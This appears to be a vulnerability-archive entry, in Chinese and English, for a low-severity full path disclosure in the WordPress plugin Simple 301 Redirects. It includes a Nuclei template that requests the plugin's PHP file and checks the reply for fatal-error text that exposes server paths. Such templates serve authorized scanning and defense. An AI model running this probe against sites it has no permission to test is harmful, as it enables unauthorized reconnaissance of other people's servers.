---
title: 'wp-simple-301-redirects-fpd: Simple 301 Redirects - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp simple redirects
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-simple-301-redirects-fpd.yaml
biupoc_url: https://poc.biu.life/ti/H2mhYUimkjTKRspNc6cFa7HlLYArVLnyy3Tarj04_P9wIoD_y0GM9OVNaahyNx1FM9H8IC6Wymprc32b5YodwEW3cZc91AqUL4KEbMCkXOvwt0pVBA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-simple-301-redirects-fpd.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/simple-301-redirects
- https://chloechamberland.com/research/
- https://cve.imfht.com/poc_detail/db3ca39038e58b2a19f9fe30936f8d670bc21645
- https://wpscan.com/plugin/simple-301-redirects/
---

# wp-simple-301-redirects-fpd: Simple 301 Redirects - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H2mhYUimkjTKRspNc6cFa7HlLYArVLnyy3Tarj04_P9wIoD_y0GM9OVNaahyNx1FM9H8IC6Wymprc32b5YodwEW3cZc91AqUL4KEbMCkXOvwt0pVBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp simple redirects
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Simple 301 Redirects WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-simple-301-redirects-fpd

info:
  name: Simple 301 Redirects - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Simple 301 Redirects  WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain sever file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/simple-301-redirects/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/simple-301-redirects/"
  tags: debug,wordpress,wp,wp-plugin,simple-301-redirects,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plugins/simple-301-redirects/wp-simple-301-redirects.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "Uncaught Error", "simple-301-redirects")'
        condition: and
# digest: 490a0046304402206e7fba4050a62fa0fda4f6fc8d56d61d25e235164882afa99e5aeefbac7f055f0220072cef8f20640a660c8d03030a653bd6d7e6a52c9e667adb3762d27bbe0d754e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-simple-301-redirects-fpd-simple-301-redirects-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-simple-301-redirects-fpd-simple-301-redirects-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-simple-301-redirects-fpd.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/simple-301-redirects
- https://chloechamberland.com/research/
- https://cve.imfht.com/poc_detail/db3ca39038e58b2a19f9fe30936f8d670bc21645
- https://wpscan.com/plugin/simple-301-redirects/
